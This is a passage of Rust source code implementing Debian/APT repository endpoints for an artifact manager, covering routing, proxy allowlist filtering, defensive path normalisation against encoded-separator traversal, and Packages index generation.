//! Debian/APT repository handlers.
//!
//! Implements the endpoints required for `apt-get` to consume packages
//! and for uploading `.deb` files.
//!
//! Routes are mounted at `/debian/{repo_key}/...`:
//!   GET  /debian/{repo_key}/dists/{distribution}/Release                            - Release file
//!   GET  /debian/{repo_key}/dists/{distribution}/InRelease                          - Inline signed release
//!   GET  /debian/{repo_key}/dists/{distribution}/Release.gpg                        - Detached GPG signature
//!   GET  /debian/{repo_key}/dists/{distribution}/gpg-key.asc                        - Repository public key
//!   GET  /debian/{repo_key}/dists/{distribution}/{component}/binary-{arch}/Packages - Packages index
//!   GET  /debian/{repo_key}/dists/{distribution}/{component}/binary-{arch}/Packages.gz - Compressed Packages index
//!   GET  /debian/{repo_key}/dists/{distribution}/{component}/binary-{arch}/Packages.xz - XZ-compressed Packages index
//!   GET  /debian/{repo_key}/dists/{distribution}/*path                              - Catch-all dists proxy (i18n, Sources, etc.)
//!   GET  /debian/{repo_key}/gpg-key.asc                                             - Repository public key
//!   GET  /debian/{repo_key}/pool/{component}/*path                                  - Download .deb
//!   PUT  /debian/{repo_key}/pool/{component}/*path                                  - Upload .deb
//!   POST /debian/{repo_key}/upload                                                  - Upload .deb (raw body)
//!   GET  /debian/{repo_key}/{InRelease,Release,Release.gpg,Packages*}                - Flat repository (#4619)
//!   GET  /debian/{repo_key}/{dir}/*path                                             - Flat repository suite dir / package

use std::collections::BTreeSet;
use std::collections::HashMap;
use std::io::{self, Read, Write};

use axum::body::Body;
use axum::extract::{Path, State};
use axum::http::header::{CONTENT_LENGTH, CONTENT_TYPE};
use axum::http::{HeaderMap, StatusCode};
use axum::response::{IntoResponse, Response};
use axum::routing::{get, post};
use axum::Extension;
use axum::Router;
use bytes::Bytes;
use flate2::read::GzDecoder;
use flate2::Compression;
use flate2::GzBuilder;
use sha2::{Digest, Sha256};
use sqlx::PgPool;
use tracing::info;
use xz2::read::XzDecoder;

use crate::api::handlers::error_helpers::{require_openpgp_capable_key, require_signing_key};
use crate::api::handlers::proxy_helpers::{self, RepoInfo};
use crate::api::handlers::upload_body::UploadBody;
use crate::api::middleware::auth::{require_auth_basic_scope, AuthExtension};
use crate::api::{SharedState, SignedReleaseCacheEntry, SIGNED_RELEASE_CACHE_MAX_ENTRIES};
use crate::formats::debian::{
    DebControl, DebianHandler, DebianRepositoryConfig, DEBIAN_CONFIG_KEY,
};
use crate::models::repository::{RepositoryFormat, RepositoryType};
use crate::models::signing_key::SigningKey;
use crate::services::artifact_service::ArtifactService;
use crate::services::cache_classifier;
use crate::services::conda_scripts::{make_inline_script, InstallScript, ScriptKind};
use crate::services::package_analysis_service::{
    record_install_scripts, Completeness, UnanalyzedScript,
};
use crate::services::package_service::PackageService;
use crate::services::proxy_service::{ProxyService, DEFAULT_DISTS_INDEX_TTL_SECS};
use crate::services::signing_service::{
    openpgp_public_keyring, signed_cache_entry_is_fresh, signed_cache_max_age,
    signer_set_fingerprint, SigningService,
};
use crate::storage::StorageBackend;

pub(crate) const DEBIAN_BINARY_CONTENT_TYPE: &str = "application/vnd.debian.binary-package";

// ---------------------------------------------------------------------------
// Router
// ---------------------------------------------------------------------------

pub fn router() -> Router<SharedState> {
    Router::new()
        // Release files
        .route("/:repo_key/dists/:distribution/Release", get(release_file))
        .route(
            "/:repo_key/dists/:distribution/InRelease",
            get(in_release_file),
        )
        .route(
            "/:repo_key/dists/:distribution/Release.gpg",
            get(release_gpg),
        )
        // Public key endpoint
        .route("/:repo_key/gpg-key.asc", get(gpg_key_asc))
        // Public key endpoint (legacy)
        .route(
            "/:repo_key/dists/:distribution/gpg-key.asc",
            get(gpg_key_asc_legacy),
        )
        // Packages indices and i18n/Sources/etc. share a single wildcard route
        // and are dispatched in-handler. axum's matchit router rejects
        // `:component` and `*dists_path` as siblings under the same parent.
        .route(
            "/:repo_key/dists/:distribution/*dists_path",
            get(dists_dispatch),
        )
        // Pool: download and upload
        .route(
            "/:repo_key/pool/:component/*path",
            get(pool_download).put(pool_upload),
        )
        // Alternative upload endpoint
        .route("/:repo_key/upload", post(upload_raw))
        // Flat repositories (#4619, `deb <uri> /`): release documents,
        // indices and packages addressed relative to the repository root.
        // The static `dists`/`pool`/`upload`/`gpg-key.asc` segments above
        // take precedence over these parameters.
        .route("/:repo_key/:flat", get(flat_root_file))
        .route("/:repo_key/:flat/*flat_rest", get(flat_nested_file))
}

// ---------------------------------------------------------------------------
// Repository resolution
// ---------------------------------------------------------------------------

async fn resolve_debian_repo(db: &PgPool, repo_key: &str) -> Result<RepoInfo, Response> {
    proxy_helpers::resolve_repo_by_key(db, repo_key, &["debian", "apt"], "a Debian").await
}

// ---------------------------------------------------------------------------
// P2 (#2460) — pre-fetch distribution/component/architecture filter gate
// ---------------------------------------------------------------------------

/// Load the operator-configured Debian proxy filter (dist/component/arch
/// allowlists) for a repository.
///
/// An *absent* config (no `debian_config` row) yields the default (empty)
/// filter, which selects everything — i.e. the pre-#2460 full-proxy behaviour
/// is preserved for repositories with no filter set (unset = allow all).
///
/// An *error* loading the filter — a database failure, or a config row that is
/// present but cannot be parsed — must NOT be silently downgraded to that
/// allow-all default (#2672). Both are returned as an `Err(Response)` (503) so
/// the request fails CLOSED: a transient DB blip or a corrupt config can no
/// longer convert a configured request filter into no filter.
#[allow(clippy::result_large_err)]
async fn load_debian_filter(
    db: &PgPool,
    repo_id: uuid::Uuid,
) -> Result<DebianRepositoryConfig, Response> {
    let value: Option<String> = sqlx::query_scalar(
        "SELECT value FROM repository_config WHERE repository_id = $1 AND key = $2",
    )
    .bind(repo_id)
    .bind(DEBIAN_CONFIG_KEY)
    .fetch_optional(db)
    .await
    .map_err(|e| {
        // Fail CLOSED on a genuine DB error rather than treating it as
        // "no filter configured" (allow all) — see #2672.
        tracing::error!(
            repo_id = %repo_id,
            error = %e,
            "failed to load Debian proxy filter; failing closed (#2672)"
        );
        (
            StatusCode::SERVICE_UNAVAILABLE,
            "Debian proxy filter temporarily unavailable",
        )
            .into_response()
    })?;

    match value.as_deref() {
        // No config row: the documented default is "empty filter = allow all".
        None => Ok(DebianRepositoryConfig::default()),
        // A config row exists but cannot be parsed: this is an *error loading*
        // the operator's intended filter, not an unset filter, so fail closed
        // rather than fall open to allow-all (#2672).
        Some(v) => serde_json::from_str::<DebianRepositoryConfig>(v).map_err(|e| {
            tracing::error!(
                repo_id = %repo_id,
                error = %e,
                "Debian proxy filter config present but unparseable; failing closed (#2672)"
            );
            (
                StatusCode::SERVICE_UNAVAILABLE,
                "Debian proxy filter configuration is invalid",
            )
                .into_response()
        }),
    }
}

/// Response returned when a request is refused by the P2 filter. A filtered-out
/// path is answered with 404 (not 403) so the proxy does not advertise which
/// distributions/components/architectures it actually mirrors.
fn debian_filter_denied(dimension: &str, value: &str) -> Response {
    tracing::debug!(
        dimension = dimension,
        value = value,
        "debian proxy request denied by #2460 filter allowlist"
    );
    (StatusCode::NOT_FOUND, "Not found").into_response()
}

/// Response for a request refused by the #2562 encoded-separator guard. Unlike
/// a filter miss (404, which hides mirror contents), an encoded path separator
/// is a malformed request regardless of what the mirror holds, so it is
/// answered with an explicit 400 that names the reason.
fn debian_encoded_separator_rejected(path: &str) -> Response {
    tracing::debug!(
        path = path,
        "debian proxy request rejected: encoded path separator (#2562)"
    );
    (
        StatusCode::BAD_REQUEST,
        "Encoded path separators (%2f/%5c) are not permitted in Debian proxy paths",
    )
        .into_response()
}

/// Detect a percent-encoded path separator (`%2f` = `/`, `%5c` = `\`) anywhere
/// in a proxy request path, at any percent-decoding layer up to a fixpoint (so
/// a singly- OR multiply-encoded separator is caught). APT never
/// percent-encodes path separators, so a hit here is always a path-confusion or
/// traversal probe rather than a legitimate request. Note this deliberately
/// does NOT flag other encoded bytes (e.g. an epoch `%3a`), which are legal in
/// Debian filenames.
fn has_encoded_path_separator(raw: &str) -> bool {
    let mut cur = raw.to_string();
    for _ in 0..8 {
        let lower = cur.to_ascii_lowercase();
        if lower.contains("%2f") || lower.contains("%5c") {
            return true;
        }
        if !cur.contains('%') {
            return false;
        }
        match urlencoding::decode(&cur) {
            Ok(decoded) => {
                let decoded = decoded.into_owned();
                if decoded == cur {
                    // A `%` that is not part of a valid escape — no separator.
                    return false;
                }
                cur = decoded;
            }
            // Invalid UTF-8 in an escape: not a decodable separator.
            Err(_) => return false,
        }
    }
    // Pathological over-encoding: treat as suspicious and let the caller decide
    // via the normal reject path below (return true so it is refused).
    true
}

/// Pre-fetch allow/deny decision for a Debian proxy request. Each dimension is
/// checked only when supplied (`Some`); an empty allowlist for a dimension
/// permits everything. Returns a 404 [`Response`] as `Err` when any supplied
/// dimension falls outside the configured allowlist. This runs BEFORE any
/// upstream fetch, so an allowed request is left byte-identical through the P1
/// integrity/passthrough path.
#[allow(clippy::result_large_err)]
fn debian_filter_decision(
    filter: &DebianRepositoryConfig,
    distribution: Option<&str>,
    component: Option<&str>,
    arch: Option<&str>,
) -> Result<(), Response> {
    if let Some(d) = distribution {
        if !filter.distribution_selected(d) {
            return Err(debian_filter_denied("distribution", d));
        }
    }
    if let Some(c) = component {
        if !filter.component_selected(c) {
            return Err(debian_filter_denied("component", c));
        }
    }
    if let Some(a) = arch {
        if !filter.arch_selected(a) {
            return Err(debian_filter_denied("architecture", a));
        }
    }
    Ok(())
}

/// Return the component of a `dists/{dist}/*` sub-path when it is
/// component-scoped (e.g. `main/i18n/Translation-en` -> `Some("main")`),
/// or `None` for dist-level files that are not under a component
/// (`Contents-amd64.gz`, `by-hash/...`, single-segment paths). Used to scope
/// the catch-all metadata proxy to the component allowlist.
fn catchall_component(dists_path: &str) -> Option<&str> {
    let mut segments = dists_path.splitn(2, '/');
    let first = segments.next()?;
    // Not component-scoped: single-segment dist-level file, the by-hash tree,
    // or dist-level Contents indices.
    if segments.next().is_none() || first == "by-hash" || first.starts_with("Contents-") {
        return None;
    }
    Some(first)
}

/// Strip a trailing index-compression suffix (`.gz`/`.xz`/`.bz2`/`.zst`/
/// `.zstd`/`.lz4`) from a metadata leaf name, so an embedded architecture can
/// be recovered from e.g. `Contents-arm64.gz`.
fn strip_index_compression_suffix(name: &str) -> &str {
    for suffix in [".gz", ".xz", ".bz2", ".zst", ".zstd", ".lz4"] {
        if let Some(base) = name.strip_suffix(suffix) {
            return base;
        }
    }
    name
}

/// Extract the architecture a catch-all `dists/{dist}/*` metadata path is
/// scoped to, if any, so the allowlist can gate it. Recognises
/// `.../binary-<arch>/...` (Packages-family), `.../Contents-[udeb-]<arch>[.comp]`
/// (Contents index), and `.../Components-<arch>.yml[.comp]` (dep11 metadata).
///
/// Architecture-independent metadata (`all`/`source`, i18n/Translation,
/// Sources, Release, by-hash, and so on) returns `None` and is never
/// arch-gated.
fn catchall_arch(dists_path: &str) -> Option<String> {
    for seg in dists_path.split('/') {
        let candidate = if let Some(rest) = seg.strip_prefix("binary-") {
            Some(rest.to_string())
        } else if let Some(rest) = seg.strip_prefix("Contents-") {
            // `Contents-amd64.gz` and `Contents-udeb-amd64.gz`: the arch is the
            // last `-`-separated token of the compression-stripped base.
            strip_index_compression_suffix(rest)
                .rsplit('-')
                .next()
                .map(|s| s.to_string())
        } else if let Some(rest) = seg.strip_prefix("Components-") {
            // dep11 `Components-<arch>.yml[.comp]`.
            rest.split('.').next().map(|s| s.to_string())
        } else {
            None
        };
        if let Some(arch) = candidate {
            if arch.is_empty() || arch == "all" || arch == "source" {
                // Architecture-independent — not gated.
                return None;
            }
            return Some(arch);
        }
    }
    None
}

/// Percent-decode `raw` repeatedly until it stops changing (a fixpoint), so a
/// single- OR multiply-encoded sequence collapses to the exact form reqwest's
/// WHATWG URL parser will resolve when it builds the upstream request. Returns
/// `None` on invalid UTF-8 or if more than a small number of decode layers are
/// required (a pathological over-encoding, refused out of caution).
fn decode_to_fixpoint(raw: &str) -> Option<String> {
    let mut cur = raw.to_string();
    for _ in 0..8 {
        if !cur.contains('%') {
            return Some(cur);
        }
        let decoded = urlencoding::decode(&cur).ok()?.into_owned();
        if decoded == cur {
            // A `%` that is not part of a valid escape — treat as a literal.
            return Some(cur);
        }
        cur = decoded;
    }
    None
}

/// The upstream base URL to gate against, or `None` for repositories the P2
/// filter does not apply to (hosted/virtual, or a remote with no upstream).
fn repo_remote_upstream(repo: &RepoInfo) -> Option<&str> {
    if repo.repo_type == RepositoryType::Remote {
        repo.upstream_url.as_deref()
    } else {
        None
    }
}

/// Resolve the exact path reqwest will fetch for `relative`, returned relative
/// to the upstream base. This is the structural defence against gate/fetch
/// divergence: rather than hand-rolling normalisation, we build the URL the
/// same way the proxy does and let the SAME WHATWG parser reqwest uses do the
/// tab/LF/CR stripping and `.`/`..` dot-segment resolution, then gate on the
/// result — so a request like `main/%2e%09%2e/contrib` (which axum decodes to a
/// literal-tab segment that reqwest reforms into `..` -> contrib) is gated on
/// the `contrib` it actually fetches.
///
/// A belt runs first: any C0 control byte (incl. tab/LF/CR) or space in the
/// (already once-decoded) request path is refused outright rather than left to
/// be silently stripped. Escapes above the base (scheme/host/port/prefix
/// change) are refused too.
///
/// Defense-in-depth (#2562): a percent-encoded path separator — `%2f`/`%2F`
/// (`/`) or `%5c`/`%5C` (`\`) — is also refused outright. A standard APT origin
/// never decodes these as separators (Apache `AllowEncodedSlashes` defaults
/// Off), and no legitimate Debian path segment (distribution, component, or
/// `.deb` filename) contains an encoded slash or backslash, so a request
/// carrying one is a normalization/traversal probe, not a real fetch. Refusing
/// it here keeps gate/fetch parity from ever depending on how a nonstandard
/// upstream chooses to decode the sequence.
#[allow(clippy::result_large_err)]
fn normalized_debian_relpath(
    base_url: &str,
    relative: &str,
    allow_encoded_separators: bool,
) -> Result<String, Response> {
    // #2562 defense-in-depth: reject an encoded path separator (%2f/%5c) before
    // it can be forwarded opaquely upstream. reqwest keeps `%2f` encoded (it is
    // NOT split into a segment), so such a request is gated as one opaque
    // segment yet a nonstandard upstream that decodes it could still traverse.
    // APT never encodes separators, so this never blocks a legitimate path.
    if !allow_encoded_separators && has_encoded_path_separator(relative) {
        return Err(debian_encoded_separator_rejected(relative));
    }
    if relative.bytes().any(|b| b <= 0x20 || b == 0x7f) {
        return Err(debian_filter_denied("path", relative));
    }
    let base = reqwest::Url::parse(base_url).map_err(|_| debian_filter_denied("path", relative))?;
    let full = format!(
        "{}/{}",
        base_url.trim_end_matches('/'),
        relative.trim_start_matches('/')
    );
    let parsed = reqwest::Url::parse(&full).map_err(|_| debian_filter_denied("path", relative))?;
    // The normalised URL must stay on the same origin as the base — a path that
    // rewrites the host/scheme/port must never slip past the filter.
    if parsed.scheme() != base.scheme()
        || parsed.host_str() != base.host_str()
        || parsed.port_or_known_default() != base.port_or_known_default()
    {
        return Err(debian_filter_denied("path", relative));
    }
    let base_prefix = base.path().trim_end_matches('/');
    let rel = parsed
        .path()
        .strip_prefix(base_prefix)
        .map(|r| r.trim_start_matches('/'))
        .filter(|r| !r.is_empty())
        .ok_or_else(|| debian_filter_denied("path", relative))?;
    Ok(rel.to_string())
}

/// [`proxy_helpers::reject_ambiguous_client_segments`] for a Debian path, with
/// the escapes Debian may really carry left out of the check: some mirrors
/// store a version's epoch as a literal `%3a` in the file name, and an encoded
/// separator (`%2f`, `%5c`) is decided by [`normalized_debian_relpath`] and the
/// repository's `allow_encoded_separators`.
///
/// `%2b` is not left out, although very old deb-s3 versions wrote it: a `+` is
/// part of real package names (`libstdc++6`), so the name rules would not
/// recognise the package the upstream sends.
#[allow(clippy::result_large_err)]
fn reject_ambiguous_debian_segments(repo: &RepoInfo, segments: &[&str]) -> Result<(), Response> {
    static DEBIAN_ESCAPES: std::sync::LazyLock<regex::Regex> =
        std::sync::LazyLock::new(|| regex::Regex::new("(?i)%(3a|2f|5c)").expect("static regex"));
    let proxied =
        repo.repo_type == RepositoryType::Remote || repo.repo_type == RepositoryType::Virtual;
    for segment in segments {
        // `_` and not nothing: removing an escape could join two halves.
        let rest = DEBIAN_ESCAPES.replace_all(segment, "_");
        proxy_helpers::reject_ambiguous_client_segments(proxied, &[&rest])?;
    }
    Ok(())
}

/// Normalise a `dists/{distribution}/{raw_suffix}` request to the path reqwest
/// will fetch, returning `(distribution, suffix)` where `suffix` is everything
/// after `dists/{distribution}/`. Errors (404) on a control byte, over-encoding,
/// base escape, or a normalised path no longer rooted at `dists/`.
#[allow(clippy::result_large_err)]
fn normalized_dists_parts(
    base_url: &str,
    distribution: &str,
    raw_suffix: &str,
    allow_encoded_separators: bool,
) -> Result<(String, String), Response> {
    let relative = format!("dists/{}/{}", distribution, raw_suffix);
    let norm = normalized_debian_relpath(base_url, &relative, allow_encoded_separators)?;
    let mut it = norm.splitn(3, '/');
    match it.next() {
        Some("dists") => {}
        _ => return Err(debian_filter_denied("path", &norm)),
    }
    let dist = it.next().unwrap_or("").to_string();
    let suffix = it.next().unwrap_or("").to_string();
    if dist.is_empty() {
        return Err(debian_filter_denied("path", &norm));
    }
    Ok((dist, suffix))
}

/// Gate a `dists/...` proxy request on the reqwest-normalised path. Extracts the
/// effective distribution/component/architecture from the path that will
/// actually be fetched (not the raw axum segments), so encoded/tab/dot
/// traversal cannot split the gate from the fetch. `raw_suffix` is the part
/// after `dists/{distribution}/` (e.g. `Release`, `main/binary-amd64/Packages`).
#[allow(clippy::result_large_err)]
fn gate_debian_dists(
    filter: &DebianRepositoryConfig,
    base_url: &str,
    distribution: &str,
    raw_suffix: &str,
) -> Result<(), Response> {
    let (dist, suffix) = normalized_dists_parts(
        base_url,
        distribution,
        raw_suffix,
        filter.allow_encoded_separators,
    )?;
    debian_filter_decision(
        filter,
        Some(&dist),
        catchall_component(&suffix),
        catchall_arch(&suffix).as_deref(),
    )
}

/// Gate a `pool/{component}/{path}` proxy request on the reqwest-normalised
/// path. Gates the component, then the architecture (fail CLOSED: when an arch
/// allowlist is set but the `.deb` filename does not yield a parseable arch,
/// deny rather than skip). The Debian security archive's pool is
/// `pool/updates/{component}/...` (its indexes stay `dists/{suite}/{component}`),
/// so under `updates/` the next segment is the component that is gated, as
/// [`pool_file_index_component`] reads it for the index lookup. A repository
/// with a real component named `updates` is therefore gated on the segment
/// below it too (rare, and consistent with [`pool_file_index_component`]).
#[allow(clippy::result_large_err)]
fn gate_debian_pool(
    filter: &DebianRepositoryConfig,
    base_url: &str,
    component: &str,
    path: &str,
) -> Result<(), Response> {
    let relative = format!("pool/{}/{}", component, path);
    let norm = normalized_debian_relpath(base_url, &relative, filter.allow_encoded_separators)?;
    let mut it = norm.splitn(3, '/');
    match it.next() {
        Some("pool") => {}
        _ => return Err(debian_filter_denied("path", &norm)),
    }
    let comp = it.next().unwrap_or("");
    let rest = it.next().unwrap_or("");
    if comp.is_empty() || rest.is_empty() {
        return Err(debian_filter_denied("path", &norm));
    }
    let (comp, rest) = match comp {
        "updates" => match rest.split_once('/') {
            Some((c, r)) if !c.is_empty() && !r.is_empty() => (c, r),
            _ => return Err(debian_filter_denied("path", &norm)),
        },
        c => (c, rest),
    };
    debian_filter_decision(filter, None, Some(comp), None)?;
    if !filter.architectures.is_empty() {
        let filename = rest.rsplit('/').next().unwrap_or(rest);
        let decoded = decode_to_fixpoint(filename).unwrap_or_else(|| filename.to_string());
        match parse_deb_filename(&decoded).map(|d| d.arch) {
            Some(arch) => debian_filter_decision(filter, None, None, Some(&arch))?,
            None => return Err(debian_filter_denied("architecture", filename)),
        }
    }
    Ok(())
}

/// Gate the architecture of a `by-hash` metadata request, where the arch is
/// encoded in the content HASH rather than the path (so `catchall_arch` cannot
/// see it). Cross-references the requested SHA-256 against the arch-scoped
/// entries in the already-verified signed `Release`: the by-hash content is
/// served only when its hash maps to an allowed-architecture index. Unknown
/// hashes and non-SHA-256 by-hash trees fail CLOSED under an arch allowlist.
/// A no-op when no arch allowlist is configured or the request is not by-hash.
#[allow(clippy::result_large_err)]
async fn enforce_by_hash_arch(
    proxy: &ProxyService,
    repo_id: uuid::Uuid,
    repo_key: &str,
    upstream_url: &str,
    filter: &DebianRepositoryConfig,
    distribution: &str,
    raw_suffix: &str,
) -> Result<(), Response> {
    if filter.architectures.is_empty() {
        return Ok(());
    }
    let (ndist, suffix) = normalized_dists_parts(
        upstream_url,
        distribution,
        raw_suffix,
        filter.allow_encoded_separators,
    )?;
    if !suffix.contains("by-hash/") {
        return Ok(());
    }
    // A by-hash tree under a non-SHA-256 algorithm cannot be arch-resolved from
    // the SHA-256 Release table: refuse it under an arch filter.
    let want_hash = match by_hash_sha256(&suffix) {
        Some(h) => h,
        None => return Err(debian_filter_denied("by-hash", &suffix)),
    };
    let table = match load_release_checksums(proxy, repo_id, repo_key, upstream_url, &ndist).await {
        Some(t) => t,
        None => return Err(debian_filter_denied("by-hash", want_hash)),
    };
    if by_hash_arch_allowed(&table, want_hash, filter) {
        Ok(())
    } else {
        // Either the hash maps to a denied architecture, or the signed Release
        // does not vouch for it at all — fail closed under an arch filter.
        Err(debian_filter_denied("by-hash", want_hash))
    }
}

/// Decide whether a by-hash request for `want_hash` is permitted under
/// `filter`'s architecture allowlist, by cross-referencing the requested
/// SHA-256 against the signed-Release checksum table (`path -> (hash, size)`).
/// Returns `true` only when the hash is vouched for by the Release AND every
/// index path it maps to is an allowed (or architecture-independent) arch;
/// `false` for a denied arch or an unknown hash (fail closed).
fn by_hash_arch_allowed(
    table: &HashMap<String, (String, u64)>,
    want_hash: &str,
    filter: &DebianRepositoryConfig,
) -> bool {
    let mut matched = false;
    for (path, (hash, _size)) in table {
        if hash.eq_ignore_ascii_case(want_hash) {
            matched = true;
            if let Some(arch) = catchall_arch(path) {
                if !filter.arch_selected(&arch) {
                    return false;
                }
            }
        }
    }
    matched
}

// ---------------------------------------------------------------------------
// Debian metadata from filename
// ---------------------------------------------------------------------------

struct DebInfo {
    name: String,
    version: String,
    arch: String,
    package_type: String,
}

/// Parse `{name}_{version}_{arch}.deb`, `.udeb`, or `.ddeb` from a filename.
fn parse_deb_filename(filename: &str) -> Option<DebInfo> {
    let package_type = if filename.ends_with(".udeb") {
        "udeb"
    } else if filename.ends_with(".ddeb") {
        "ddeb"
    } else {
        "deb"
    };
    let (name, version, arch) = DebianHandler::parse_deb_filename(filename).ok()?;
    Some(DebInfo {
        name,
        version,
        arch,
        package_type: package_type.to_string(),
    })
}

// ---------------------------------------------------------------------------
// Packages index generation
// ---------------------------------------------------------------------------

#[derive(Clone, Debug)]
struct PackageEntry {
    control: DebControl,
    filename: String,
    size: i64,
    sha256: String,
    sha1: Option<String>,
    md5: Option<String>,
}

type DebianArtifactRow = (
    String,
    i64,
    String,
    Option<String>,
    Option<String>,
    Option<serde_json::Value>,
);

/// Build the text for a Packages index from a list of entries.
fn build_packages_text(entries: &[PackageEntry]) -> String {
    let mut text = String::new();
    for (i, entry) in entries.iter().enumerate() {
        if i > 0 {
            text.push('\n');
        }
        push_packages_entry(&mut text, entry);
    }
    text
}

fn push_packages_entry(text: &mut String, entry: &PackageEntry) {
    let control = &entry.control;
    push_control_field(text, "Package", &control.package);
    push_control_field(text, "Version", &control.version);
    push_control_field(text, "Architecture", &control.architecture);
    push_optional_control_field(text, "Maintainer", control.maintainer.as_deref());
    if let Some(size) = control.installed_size {
        push_control_field(text, "Installed-Size", &size.to_string());
    }
    push_dependency_field(text, "Depends", control.depends.as_ref());
    push_dependency_field(text, "Pre-Depends", control.pre_depends.as_ref());
    push_dependency_field(text, "Recommends", control.recommends.as_ref());
    push_dependency_field(text, "Suggests", control.suggests.as_ref());
    push_dependency_field(text, "Conflicts", control.conflicts.as_ref());
    push_dependency_field(text, "Provides", control.provides.as_ref());
    push_dependency_field(text, "Replaces", control.replaces.as_ref());
    push_optional_control_field(text, "Section", control.section.as_deref());
    push_optional_control_field(text, "Priority", control.priority.as_deref());
    push_optional_control_field(text, "Homepage", control.homepage.as_deref());
    push_optional_control_field(text, "Source", control.source.as_deref());

    let mut extra_fields: Vec<_> = control.extra.iter().collect();
    extra_fields.sort_by_key(|(key, _)| *key);
    for (key, value) in extra_fields {
        push_control_field(text, key, value);
    }

    push_optional_control_field(text, "Description", control.description.as_deref());
    push_control_field(text, "Filename", &entry.filename);
    push_control_field(text, "Size", &entry.size.to_string());
    push_optional_control_field(text, "MD5sum", entry.md5.as_deref());
    push_optional_control_field(text, "SHA1", entry.sha1.as_deref());
    push_control_field(text, "SHA256", &entry.sha256);
}

fn push_optional_control_field(text: &mut String, key: &str, value: Option<&str>) {
    if let Some(value) = value.filter(|v| !v.trim().is_empty()) {
        push_control_field(text, key, value);
    }
}

fn push_dependency_field(text: &mut String, key: &str, values: Option<&Vec<String>>) {
    let Some(values) = values else {
        return;
    };
    if values.is_empty() {
        return;
    }
    push_control_field(text, key, &values.join(", "));
}

fn push_control_field(text: &mut String, key: &str, value: &str) {
    let normalized = normalize_newlines(value);
    let mut lines = normalized.lines();
    let Some(first) = lines.next() else {
        return;
    };
    text.push_str(key);
    text.push_str(": ");
    text.push_str(first);
    text.push('\n');
    for line in lines {
        text.push(' ');
        text.push_str(if line.is_empty() { "." } else { line });
        text.push('\n');
    }
}

fn json_string<'a>(metadata: &'a serde_json::Value, key: &str) -> Option<&'a str> {
    metadata.get(key).and_then(|v| v.as_str())
}

fn control_from_metadata_or_filename(
    metadata: Option<&serde_json::Value>,
    fallback: &DebInfo,
) -> DebControl {
    if let Some(meta) = metadata {
        if let Some(control_value) = meta.get("control") {
            if let Ok(control) = serde_json::from_value::<DebControl>(control_value.clone()) {
                if !control.package.is_empty()
                    && !control.version.is_empty()
                    && !control.architecture.is_empty()
                {
                    return control;
                }
            }
        }

        let mut control = DebControl {
            package: json_string(meta, "package")
                .or_else(|| json_string(meta, "name"))
                .unwrap_or(&fallback.name)
                .to_string(),
            version: json_string(meta, "version")
                .unwrap_or(&fallback.version)
                .to_string(),
            architecture: json_string(meta, "architecture")
                .unwrap_or(&fallback.arch)
                .to_string(),
            description: json_string(meta, "description").map(str::to_string),
            maintainer: json_string(meta, "maintainer").map(str::to_string),
            section: json_string(meta, "section").map(str::to_string),
            priority: json_string(meta, "priority").map(str::to_string),
            homepage: json_string(meta, "homepage").map(str::to_string),
            source: json_string(meta, "source").map(str::to_string),
            ..DebControl::default()
        };
        if control.description.is_none() {
            control.description = Some("No description available".to_string());
        }
        return control;
    }

    DebControl {
        package: fallback.name.clone(),
        version: fallback.version.clone(),
        architecture: fallback.arch.clone(),
        description: Some("No description available".to_string()),
        ..DebControl::default()
    }
}

fn package_matches_requested_arch(package_arch: &str, requested_arch: &str) -> bool {
    if requested_arch == "all" {
        package_arch == "all"
    } else {
        package_arch == requested_arch || package_arch == "all"
    }
}

/// The `Packages` index text for `component`/`arch`, exactly as
/// `dists/<dist>/<component>/binary-<arch>/Packages` serves it.
#[cfg(test)]
pub(crate) async fn render_packages_index(
    db: &PgPool,
    repo_id: uuid::Uuid,
    component: &str,
    arch: &str,
) -> Result<String, StatusCode> {
    let entries = fetch_package_entries(db, &[repo_id], component, arch)
        .await
        .map_err(|r| r.status())?;
    Ok(build_packages_text(&entries))
}

/// Fetch all package entries for a given repo, component, and architecture.
async fn fetch_package_entries(
    db: &PgPool,
    repo_ids: &[uuid::Uuid],
    component: &str,
    arch: &str,
) -> Result<Vec<PackageEntry>, Response> {
    // `repo_ids` is in priority order: a pool path two members share lists the
    // first member's copy, the one the virtual download walk serves
    let artifacts: Vec<DebianArtifactRow> = sqlx::query_as(
        r#"
        SELECT path, size_bytes, checksum_sha256, checksum_sha1, checksum_md5, metadata
        FROM (
            SELECT DISTINCT ON (a.path)
                   a.name, a.version, a.path, a.size_bytes, a.checksum_sha256,
                   a.checksum_sha1, a.checksum_md5, am.metadata
            FROM artifacts a
            JOIN unnest($1::uuid[]) WITH ORDINALITY AS src(id, ord) ON src.id = a.repository_id
            LEFT JOIN artifact_metadata am ON am.artifact_id = a.id
            WHERE a.is_deleted = false
              AND a.path LIKE 'pool/' || $2 || '/%' ESCAPE '\'
            ORDER BY a.path, src.ord
        ) first_copy
        ORDER BY name, version, path
        "#,
    )
    .bind(repo_ids)
    .bind(super::escape_like_literal(component))
    .fetch_all(db)
    .await
    .map_err(crate::api::handlers::db_err)?;

    let mut entries = Vec::new();
    for a in &artifacts {
        let (path, size_bytes, checksum_sha256, checksum_sha1, checksum_md5, metadata) = a;
        let filename = path.rsplit('/').next().unwrap_or(path);
        let deb_info = match parse_deb_filename(filename) {
            Some(info) => info,
            None => continue,
        };

        let control = control_from_metadata_or_filename(metadata.as_ref(), &deb_info);

        if !package_matches_requested_arch(&control.architecture, arch) {
            continue;
        }

        entries.push(PackageEntry {
            control,
            filename: path.clone(),
            size: *size_bytes,
            sha256: checksum_sha256.clone(),
            sha1: checksum_sha1.clone(),
            md5: checksum_md5.clone(),
        });
    }

    Ok(entries)
}

// ---------------------------------------------------------------------------
// Release content generation (shared by Release, InRelease, Release.gpg)
// ---------------------------------------------------------------------------

/// Default values for Debian/APT Release Origin and Label fields.
const DEFAULT_APT_ORIGIN: &str = "artifact-keeper";
const DEFAULT_APT_LABEL: &str = "artifact-keeper";

/// Returns `true` when `s` contains any line-ending character
/// (`\n`, `\r\n`, or bare `\r`).
fn contains_newline(s: &str) -> bool {
    s.contains('\n') || s.contains('\r')
}

/// Normalize `\r\n` and bare `\r` to plain `\n` so that
/// `.lines()` and friends operate on a single canonical form.
fn normalize_newlines(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut chars = s.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '\r' => {
                if chars.peek() == Some(&'\n') {
                    chars.next();
                }
                out.push('\n');
            }
            other => out.push(other),
        }
    }
    out
}

/// Format a multi-line description string according to the deb822
/// continuation convention: the first line carries no leading
/// space; every subsequent non-empty line is trimmed and prefixed with
/// a single space; empty lines are rendered as a bare ` .` (space-dot).
///
/// Example input:
